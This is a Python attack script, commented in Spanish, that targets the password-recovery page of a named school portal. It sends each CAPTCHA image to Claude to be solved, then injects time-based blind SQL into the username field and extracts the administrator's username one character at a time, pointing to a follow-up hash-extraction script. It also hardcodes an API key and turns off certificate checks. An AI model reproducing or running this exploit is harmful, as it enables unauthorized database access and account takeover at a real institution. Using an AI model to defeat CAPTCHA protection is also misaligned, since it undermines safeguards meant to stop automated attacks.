import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

# ¡OJO AQUÍ! La consulta ahora busca el nombre de usuario, no el password.
# Si el campo no se llama 'Usuario' o 'Rol', tendrás que ajustarlo.
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)

MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def make_request(session, condition):
    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")
            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue

            # Inyectamos la condición Time-Based
            payload = f"2025090059'; IF ({condition}) WAITFOR DELAY '0:0:4'--"

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            start_time = time.time()
            res = session.post(URL, data=data, verify=False, timeout=15)
            elapsed = time.time() - start_time

            if "Captcha incorrecto" in res.text:
                continue

            print(f"    [?] Tiempo: {elapsed:.2f}s", end="\r")
            return elapsed > 3.5  # Verdadero si tardó más de 3.5s

        except requests.exceptions.RequestException:
            time.sleep(2)
            continue


def extract_admin_username():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    print(f"[*] Iniciando extracción del nombre de usuario del Admin...")
    print("[*] Esto pedirá muchos captchas. Sé paciente...\n")

    username_extraido = ""

    # Extraemos los primeros 10 caracteres
    for pos in range(1, 11):
        low, high = 32, 126
        found_char = "?"

        while low <= high:
            mid = (low + high) // 2
            # LA CONSULTA CLAVE: Busca el nombre del usuario admin
            condition = f"ASCII(SUBSTRING((SELECT TOP 1 Usuario FROM Usuarios WHERE Rol = 'Admin'),{pos},1)) > {mid}"

            if make_request(session, condition):
                low = mid + 1
            else:
                condition_eq = f"ASCII(SUBSTRING((SELECT TOP 1 Usuario FROM Usuarios WHERE Rol = 'Admin'),{pos},1)) = {mid}"
                if make_request(session, condition_eq):
                    found_char = chr(mid)
                    break
                else:
                    high = mid - 1

        if found_char == "?" or found_char == "\x00":
            print("\n[-] No se pudo encontrar el carácter. Deteniendo.")
            break

        username_extraido += found_char
        print(
            f"\n[+] Carácter {pos} encontrado: {found_char} -> Usuario parcial: {username_extraido}\n"
        )

    return username_extraido


if __name__ == "__main__":
    print("\n" + "=" * 50)
    usuario_admin = extract_admin_username()
    print(f"[+] NOMBRE DE USUARIO EXTRAÍDO: {usuario_admin}")
    print("=" * 50)
    print("\n[*] Ahora usa ese nombre en el script de extracción de hash.")
